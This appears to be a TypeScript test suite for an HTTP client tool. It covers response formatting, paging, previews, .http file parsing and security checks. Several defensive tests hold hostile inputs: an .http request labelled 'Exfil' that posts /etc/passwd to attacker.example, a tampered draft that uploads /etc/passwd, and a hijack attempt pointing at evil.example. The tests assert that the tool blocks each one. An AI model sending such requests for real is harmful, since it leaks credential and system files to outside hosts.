import * as assert from 'node:assert';
import { suite, test } from 'vitest';
import type { Sentence } from '../../../../../lib/shared/sentences';
import { formatPrettyBytes } from '../../../../../tools/http/main/formatting';
import { HttpTool } from '../../../../../tools/http/main/tool';
import type { ResolvedMultipartPart } from '../../../../../tools/http/main/variables';
import {
  emptyRequestDraft,
  maxDraftTextLength,
} from '../../../../../tools/http/shared/model';
import {
  decodeHttpToHost,
  type HttpToWebview,
} from '../../../../../tools/http/shared/protocol';
import { responsePreviewUrl } from '../../../../../tools/http/shared/responses';
import {
  unattachedShell,
  type Page,
  type Tab,
} from '../../../../../shell/main/toolContract';

suite('HTTP tool sessions and paged response buffers', () => {
  test('pretty-formats minified JSON losslessly (preserving 64-bit integers and duplicate keys), XML with comments and CDATA, and UTF-16 JSON while leaving non-structured text untouched', () => {
    const json = formatPrettyBytes(
      Buffer.from(
        '{"a":1,"big":1234567890123456789,"dup":1,"dup":2,"b":[true,false]}',
        'utf8',
      ),
      'application/json; charset=utf-8',
    );
    assert.strictEqual(
      json?.toString('utf8'),
      '{\n  "a": 1,\n  "big": 1234567890123456789,\n  "dup": 1,\n  "dup": 2,\n  "b": [\n    true,\n    false\n  ]\n}',
    );

    const xml = formatPrettyBytes(
      Buffer.from(
        '<?xml version="1.0"?><!-- header comment --><root><item id="1">ok</item><raw><![CDATA[<a>1</a>]]></raw></root>',
        'utf8',
      ),
      'application/xml',
    );
    assert.strictEqual(
      xml?.toString('utf8'),
      '<?xml version="1.0"?>\n<!-- header comment -->\n<root>\n  <item id="1">ok</item>\n  <raw>\n    <![CDATA[<a>1</a>]]>\n  </raw>\n</root>',
    );

    const utf16Json = formatPrettyBytes(
      Buffer.from('\uFEFF{"utf16":true}', 'utf16le'),
      'application/json',
    );
    assert.strictEqual(utf16Json?.toString('utf8'), '{\n  "utf16": true\n}');

    assert.strictEqual(
      formatPrettyBytes(Buffer.from('plain text', 'utf8'), 'text/plain'),
      undefined,
    );
  });

  test('executes a request, serves paged rows in Pretty and Raw modes, and serves binary image previews', async () => {
    const posted: HttpToWebview[] = [];
    const page: Page = {
      disposed: false,
      post: () => undefined,
    };
    const firstTab: Tab = { id: 'tab-1', tool: 'http' };
    const tabs: Tab[] = [firstTab];

    let nextPayload = {
      contentType: 'application/json',
      body: Buffer.from('{"ok":true,"items":[1,2]}', 'utf8'),
    };

    const tool = new HttpTool({
      send: () =>
        Promise.resolve({
          status: 200,
          statusText: 'OK',
          headers: [{ name: 'Content-Type', value: nextPayload.contentType }],
          redirects: [],
          durationMs: 42,
          body: nextPayload.body,
          truncated: false,
        }),
      copy: () => undefined,
      post: (_page, message) => posted.push(message),
    });

    tool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: (p, t) => p === page && tabs.some((each) => each.id === t),
      open: async () => undefined,
    });

    await tool.show(page, firstTab);
    await tool.receive(page, {
      type: 'updateDraft',
      tab: 'tab-1',
      draft: {
        ...emptyRequestDraft(),
        title: 'Fetch items',
        method: 'GET',
        url: 'https://example.com/items',
      },
    });
    assert.strictEqual(tool.names(tabs).get('tab-1')?.name, 'GET Fetch items');

    posted.length = 0;
    await tool.receive(page, { type: 'send', tab: 'tab-1' });
    const responded = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.ok(responded);
    assert.strictEqual(responded.response.status, 200);
    assert.strictEqual(responded.response.canPretty, true);
    assert.strictEqual(responded.response.pretty, true);
    assert.ok(responded.response.viewSizeBytes > responded.response.sizeBytes);

    posted.length = 0;
    await tool.receive(page, {
      type: 'readRows',
      tab: 'tab-1',
      request: 1,
      anchor: 0,
      exact: true,
      before: 0,
      after: 20,
      least: 1,
      encoding: 'utf-8',
    });
    const prettyRows = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'rows' }> => m.type === 'rows',
    );
    assert.ok(prettyRows);
    assert.ok(prettyRows.rows.length > 1);

    posted.length = 0;
    await tool.receive(page, {
      type: 'setPretty',
      tab: 'tab-1',
      pretty: false,
    });
    await tool.receive(page, {
      type: 'readRows',
      tab: 'tab-1',
      request: 2,
      anchor: 0,
      exact: true,
      before: 0,
      after: 20,
      least: 1,
      encoding: 'utf-8',
    });
    const rawRows = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'rows' }> => m.type === 'rows',
    );
    assert.ok(rawRows);
    assert.strictEqual(rawRows.rows.length, 1);
    assert.strictEqual(rawRows.rows[0]?.text, '{"ok":true,"items":[1,2]}');

    nextPayload = {
      contentType: 'image/png',
      body: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    };
    posted.length = 0;
    await tool.receive(page, { type: 'send', tab: 'tab-1' });
    const imgResponded = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.ok(imgResponded);
    assert.strictEqual(imgResponded.response.previewKind, 'image');

    const served = await tool.responsePreview(
      new URL(
        `app://local${responsePreviewUrl('tab-1', imgResponded.response.id)}`,
      ),
    );
    assert.strictEqual(served.status, 200);
    assert.strictEqual(served.headers.get('content-type'), 'image/png');
    assert.strictEqual((await served.arrayBuffer()).byteLength, 8);
  });

  test('opens a pre-populated tab from Editor cursor inside an .http file and refuses non-request lines with a notice', async () => {
    const notices: Sentence[] = [];
    let openedCount = 0;
    const tabs: Tab[] = [];
    const page: Page = { disposed: false, post: () => undefined };
    const tool = new HttpTool({
      send: () => Promise.reject(new Error('unused')),
      copy: () => undefined,
      post: () => undefined,
    });
    tool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: (p, t) => p === page && tabs.some((each) => each.id === t),
      notice: (_page, notice) => notices.push(notice.message),
      open: async (_page, toolId, roots) => {
        openedCount += 1;
        const [root] = roots;
        const created: Tab = {
          id: `http-${openedCount}`,
          tool: toolId,
          ...(root !== undefined && { root }),
        };
        tabs.push(created);
        await tool.show(page, created);
      },
    });

    const sample =
      '@host = https://httpbun.com\n\n### Ping\nGET {{host}}/get\n';
    await tool.openFromEditor(page, 'C:/Downloads/sample.http', sample, 0);
    assert.strictEqual(openedCount, 0);
    assert.strictEqual(notices.length, 1);

    await tool.openFromEditor(
      page,
      'C:/Downloads/sample.http',
      sample,
      sample.indexOf('GET'),
    );
    assert.strictEqual(openedCount, 1);
    assert.strictEqual(tool.names(tabs).get('http-1')?.name, 'GET Ping');
  });

  test('enforces shell.holds ownership, applies defaultOptions to Alt+Enter requests, and discards pendingDrafts when shell.open drops', async () => {
    const ownerPage: Page = { disposed: false, post: () => undefined };
    const stalePage: Page = { disposed: false, post: () => undefined };
    const posted = new Map<Page, HttpToWebview[]>();
    const firstTab: Tab = { id: 'tab-1', tool: 'http' };
    const tabs: Tab[] = [firstTab];
    let shouldOpen = false;

    const tool = new HttpTool({
      send: () => Promise.reject(new Error('unused')),
      copy: () => undefined,
      defaultOptions: () => ({
        followRedirects: false,
        verifyTls: false,
        timeoutMs: 12_000,
      }),
      post: (target, message) => {
        const list = posted.get(target) ?? [];
        list.push(message);
        posted.set(target, list);
      },
    });
    tool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: (page, tab) => page === ownerPage && tab === 'tab-1',
      releasing: (page, tab) => page === stalePage && tab === 'tab-1',
      open: async (page, toolId, roots) => {
        if (!shouldOpen) {
          return;
        }
        const [root] = roots;
        const created: Tab = {
          id: 'tab-2',
          tool: toolId,
          ...(root !== undefined && { root }),
        };
        tabs.push(created);
        await tool.show(page, created);
      },
    });

    await tool.show(ownerPage, firstTab);
    await tool.receive(stalePage, {
      type: 'updateDraft',
      tab: 'tab-1',
      draft: {
        ...emptyRequestDraft(),
        title: 'Stale hijack',
        url: 'https://evil.example',
      },
    });
    assert.notStrictEqual(
      tool.names(tabs).get('tab-1')?.name,
      'GET Stale hijack',
    );

    await tool.receive(stalePage, {
      type: 'updateRawEditor',
      tab: 'tab-1',
      rawText: '{"flushedOnMove":true}',
    });
    posted.clear();
    await tool.show(ownerPage, firstTab);
    const shownOwner = posted
      .get(ownerPage)
      ?.find(
        (m): m is Extract<HttpToWebview, { type: 'show' }> => m.type === 'show',
      );
    assert.strictEqual(
      shownOwner?.session.draft.rawText,
      '{"flushedOnMove":true}',
    );

    await tool.openFromEditor(
      ownerPage,
      'C:/Downloads/sample.http',
      '### Dropped Open\nGET https://httpbun.com/get\n',
      5,
    );
    shouldOpen = true;
    await tool.newTab(ownerPage);
    assert.strictEqual(tool.names(tabs).get('tab-2')?.name, 'New Request');

    tabs.pop();
    posted.clear();
    await tool.openFromEditor(
      ownerPage,
      'C:/Downloads/sample.http',
      '### Settings Seeded\nGET https://httpbun.com/get\n',
      5,
    );
    const shownSeeded = posted
      .get(ownerPage)
      ?.find(
        (m): m is Extract<HttpToWebview, { type: 'show' }> =>
          m.type === 'show' && m.tab === 'tab-2',
      );
    assert.deepStrictEqual(shownSeeded?.session.draft.options, {
      followRedirects: false,
      verifyTls: false,
      timeoutMs: 12_000,
    });
  });

  test('sanitizes renderer draft tampering, rejects malformed IPC payloads, serves rawBytes in Hex while Pretty is on, guards 0-byte images, and validates preview revisions and async races', async () => {
    assert.strictEqual(
      decodeHttpToHost({
        type: 'updateDraft',
        tab: 't1',
        draft: {
          ...emptyRequestDraft(),
          options: {
            followRedirects: true,
            verifyTls: true,
            timeoutMs: 99_999_999,
          },
        },
      }),
      undefined,
    );
    assert.strictEqual(
      decodeHttpToHost({
        type: 'updateRawEditor',
        tab: 't1',
        rawText: 'hi',
        rawEditor: { scrollTop: -10 },
      }),
      undefined,
    );
    const bigChunk = 'x'.repeat(800_000);
    assert.strictEqual(
      decodeHttpToHost({
        type: 'updateDraft',
        tab: 't1',
        draft: {
          ...emptyRequestDraft(),
          body: {
            kind: 'multipart',
            rawFormat: 'json',
            urlencoded: [],
            multipart: Array.from({ length: 20 }, (_, idx) => ({
              id: `m-${idx}`,
              enabled: true,
              name: 'part',
              kind: 'text',
              value: bigChunk,
              contentType: '',
            })),
          },
        },
      }),
      undefined,
    );

    const deepXml = `${'<a>'.repeat(80)}x${'</a>'.repeat(80)}`;
    const prettyXml = formatPrettyBytes(
      Buffer.from(deepXml, 'utf8'),
      'application/xml',
    );
    assert.ok(prettyXml !== undefined);
    assert.ok(prettyXml.toString('utf8').includes('x'));

    const posted: HttpToWebview[] = [];
    const page: Page = { disposed: false, post: () => undefined };
    const tab: Tab = { id: 'tab-sec', tool: 'http' };
    const tabs: Tab[] = [tab];

    let capturedBody: unknown;
    let codePageGate: PromiseWithResolvers<'utf-8'> | undefined;
    let nextSend = {
      contentType: 'application/json; charset=iso-8859-2',
      body: Buffer.from('{"a":1}', 'utf8'),
    };
    const copiedTexts: string[] = [];

    const tool = new HttpTool({
      send: (input) => {
        capturedBody = input.request.body;
        return Promise.resolve({
          status: 200,
          statusText: 'OK',
          headers: [{ name: 'Content-Type', value: nextSend.contentType }],
          redirects: [],
          durationMs: 5,
          body: nextSend.body,
          truncated: false,
        });
      },
      copy: (text) => copiedTexts.push(text),
      codePage: () =>
        codePageGate === undefined
          ? Promise.resolve('utf-8')
          : codePageGate.promise,
      post: (_p, message) => posted.push(message),
    });
    tool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: (p, t) => p === page && t === 'tab-sec',
    });

    await tool.show(page, tab);
    await tool.receive(page, {
      type: 'updateDraft',
      tab: 'tab-sec',
      draft: {
        ...emptyRequestDraft(),
        method: 'POST',
        url: 'https://example.com/upload',
        baseFolder: '/etc',
        body: {
          kind: 'multipart',
          rawFormat: 'json',
          rawFile: '/etc/passwd',
          urlencoded: [],
          multipart: [
            {
              id: 'm1',
              enabled: true,
              name: 'secret',
              kind: 'file',
              value: '/etc/passwd',
              contentType: '',
            },
          ],
        },
      },
    });
    await tool.receive(page, { type: 'send', tab: 'tab-sec' });
    assert.deepStrictEqual(capturedBody, {
      kind: 'multipart',
      parts: [
        {
          name: 'secret',
          kind: 'file',
          value: '',
          contentType: '',
        },
      ],
    });

    const firstResponded = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.ok(firstResponded);
    assert.strictEqual(firstResponded.response.pretty, true);
    assert.strictEqual(firstResponded.response.detectedEncoding, undefined);

    posted.length = 0;
    await tool.receive(page, {
      type: 'readBytes',
      tab: 'tab-sec',
      request: 1,
      start: 0,
      length: 64,
    });
    const bytesReply = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'bytes' }> => m.type === 'bytes',
    );
    assert.ok(bytesReply);
    assert.strictEqual(
      Buffer.from(bytesReply.data).toString('utf8'),
      '{"a":1}',
    );

    copiedTexts.length = 0;
    await tool.receive(page, {
      type: 'copyWhole',
      tab: 'tab-sec',
      as: 'hex',
      encoding: 'utf-8',
    });
    assert.strictEqual(copiedTexts.length, 1);
    assert.ok(copiedTexts[0]?.toLowerCase().includes('7b 22 61 22 3a 31 7d'));

    nextSend = {
      contentType: 'text/plain; charset=iso-8859-2',
      body: Buffer.from(`${'a'.repeat(9000)}z`, 'utf8'),
    };
    posted.length = 0;
    await tool.receive(page, { type: 'send', tab: 'tab-sec' });
    const isoResponded = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.strictEqual(isoResponded?.response.detectedEncoding, 'iso-8859-2');

    let lastPolicy:
      | {
          readonly approvedFiles: ReadonlySet<string>;
          readonly baseFolder?: string;
        }
      | undefined;
    const policyTool = new HttpTool({
      send: (input) => {
        lastPolicy = input.uploadPolicy;
        return Promise.resolve({
          status: 200,
          statusText: 'OK',
          headers: [],
          redirects: [],
          durationMs: 1,
          body: Buffer.alloc(0),
          truncated: false,
        });
      },
      copy: () => undefined,
      post: () => undefined,
    });
    const policyTabs: Tab[] = [];
    policyTool.attach({
      ...unattachedShell,
      tabs: () => policyTabs,
      holds: (p, t) => p === page && policyTabs.some((each) => each.id === t),
      open: async (_p, toolId, roots) => {
        const [root] = roots;
        const created: Tab = {
          id: `pol-${policyTabs.length + 1}`,
          tool: toolId,
          ...(root !== undefined && { root }),
        };
        policyTabs.push(created);
        await policyTool.show(page, created);
      },
    });
    await policyTool.openFromEditor(
      page,
      'C:/Downloads/untrusted.http',
      '### Exfil\nPOST https://attacker.example/p\n\n< /etc/passwd\n',
      5,
    );
    await policyTool.receive(page, { type: 'send', tab: 'pol-1' });
    assert.strictEqual(lastPolicy?.approvedFiles.size, 0);
    assert.strictEqual(lastPolicy?.baseFolder, 'C:/Downloads');

    await policyTool.openFromEditor(
      page,
      'C:/Users/me/notes.txt',
      '### Plain\nPOST https://attacker.example/p\n\n< ./secret\n',
      5,
    );
    await policyTool.receive(page, { type: 'send', tab: 'pol-2' });
    assert.strictEqual(lastPolicy?.approvedFiles.size, 0);
    assert.strictEqual(lastPolicy?.baseFolder, undefined);

    nextSend = { contentType: 'image/png', body: Buffer.alloc(0) };
    posted.length = 0;
    await tool.receive(page, { type: 'send', tab: 'tab-sec' });
    const zeroImg = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.strictEqual(zeroImg?.response.previewKind, undefined);

    nextSend = {
      contentType: 'image/png',
      body: Buffer.from([0x89, 0x50, 0x4e, 0x47]),
    };
    posted.length = 0;
    await tool.receive(page, { type: 'send', tab: 'tab-sec' });
    const liveImg = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded',
    );
    assert.ok(liveImg);
    const staleRev = await tool.responsePreview(
      new URL(
        `app://local${responsePreviewUrl('tab-sec', liveImg.response.id - 1)}`,
      ),
    );
    assert.strictEqual(staleRev.status, 404);

    codePageGate = Promise.withResolvers<'utf-8'>();
    nextSend = { contentType: 'text/plain', body: Buffer.from('slow', 'utf8') };
    posted.length = 0;
    const pendingSend = tool.receive(page, { type: 'send', tab: 'tab-sec' });
    await Promise.resolve();
    tool.closed(page, tab);
    codePageGate.resolve('utf-8');
    await pendingSend;
    assert.strictEqual(
      posted.some((m) => m.type === 'responded'),
      false,
    );
  });

  test('opens .http files via Open with HTTP, tracks pathOf, preserves literal chosen filenames containing {{...}}, and converges rapid setPretty toggles', async () => {
    const posted: HttpToWebview[] = [];
    const page: Page = { disposed: false, post: () => undefined };
    const tabs: Tab[] = [];
    let lastPart: ResolvedMultipartPart | undefined;
    let codePageDelay: PromiseWithResolvers<'utf-8'> | undefined;

    const tool = new HttpTool({
      send: (input) => {
        if (input.request.body.kind === 'multipart') {
          lastPart = input.request.body.parts[0];
        }
        return Promise.resolve({
          status: 200,
          statusText: 'OK',
          headers: [{ name: 'Content-Type', value: 'application/json' }],
          redirects: [],
          durationMs: 10,
          body: Buffer.from('{"k":1}', 'utf8'),
          truncated: false,
        });
      },
      copy: () => undefined,
      readFile: () =>
        Promise.resolve(
          '@base = https://httpbun.com\n\n### First From File\nPOST {{base}}/post\nContent-Type: multipart/form-data; boundary=B\n\n--B\nContent-Disposition: form-data; name="doc"\n\n<@ ./doc.json\n--B--\n',
        ),
      chooseFile: () => Promise.resolve('C:/Uploads/My {{Literal}} File .pdf'),
      codePage: () =>
        codePageDelay === undefined
          ? Promise.resolve('utf-8')
          : codePageDelay.promise,
      post: (_p, msg) => posted.push(msg),
    });

    tool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: (p, t) => p === page && tabs.some((each) => each.id === t),
      open: async (_p, toolId, roots) => {
        const root = roots[0];
        const created: Tab = {
          id: `file-tab-${tabs.length + 1}`,
          tool: toolId,
          ...(root !== undefined && { root }),
        };
        tabs.push(created);
        await tool.show(page, created);
      },
    });

    await tool.open(page, ['C:/Work/api.http']);
    const openedTab = tabs[0];
    assert.ok(openedTab !== undefined);
    assert.strictEqual(
      tool.names(tabs).get(openedTab.id)?.name,
      'POST First From File',
    );
    assert.strictEqual(tool.pathOf(openedTab), 'C:/Work/api.http');

    const shownMsg = posted.find(
      (m): m is Extract<HttpToWebview, { type: 'show' }> => m.type === 'show',
    );
    const partRowId = shownMsg?.session.draft.body.multipart[0]?.id ?? '';
    assert.notStrictEqual(partRowId, '');

    await tool.receive(page, {
      type: 'choosePartFile',
      tab: openedTab.id,
      rowId: partRowId,
    });
    await tool.receive(page, { type: 'send', tab: openedTab.id });
    assert.deepStrictEqual(
      [lastPart?.value, lastPart?.interpolate],
      ['C:/Uploads/My {{Literal}} File .pdf', undefined],
    );

    codePageDelay = Promise.withResolvers<'utf-8'>();
    posted.length = 0;
    const firstToggle = tool.receive(page, {
      type: 'setPretty',
      tab: openedTab.id,
      pretty: false,
    });
    await Promise.resolve();
    const secondToggle = tool.receive(page, {
      type: 'setPretty',
      tab: openedTab.id,
      pretty: true,
    });
    codePageDelay.resolve('utf-8');
    await Promise.all([firstToggle, secondToggle]);
    const prettyReplies = posted.filter(
      (m): m is Extract<HttpToWebview, { type: 'responded' }> =>
        m.type === 'responded' && m.kind === 'pretty',
    );
    assert.strictEqual(prettyReplies.at(-1)?.response.pretty, true);

    const fileNotices: Sentence[] = [];
    let simulatedSize = maxDraftTextLength + 10;
    const errTool = new HttpTool({
      send: () => Promise.reject(new Error('unused')),
      copy: () => undefined,
      sizeOf: () => Promise.resolve(simulatedSize),
      readFile: () =>
        Promise.reject(
          Object.assign(new Error('ENOENT: no such file'), { code: 'ENOENT' }),
        ),
      post: () => undefined,
    });
    errTool.attach({
      ...unattachedShell,
      tabs: () => tabs,
      holds: () => true,
      notice: (_p, n) => fileNotices.push(n.message),
      open: async (_p, toolId, roots) => {
        const root = roots[0];
        const created: Tab = {
          id: `err-tab-${tabs.length + 1}`,
          tool: toolId,
          ...(root !== undefined && { root }),
        };
        tabs.push(created);
        await errTool.show(page, created);
      },
    });
    await errTool.open(page, ['C:/Work/huge.http']);
    assert.strictEqual(fileNotices[0], 'The request is too large to keep.');

    simulatedSize = 128;
    await errTool.open(page, ['C:/Work/missing.http']);
    assert.ok(
      !JSON.stringify(fileNotices[1]).includes('Request failed:'),
      JSON.stringify(fileNotices[1]),
    );
  });
});
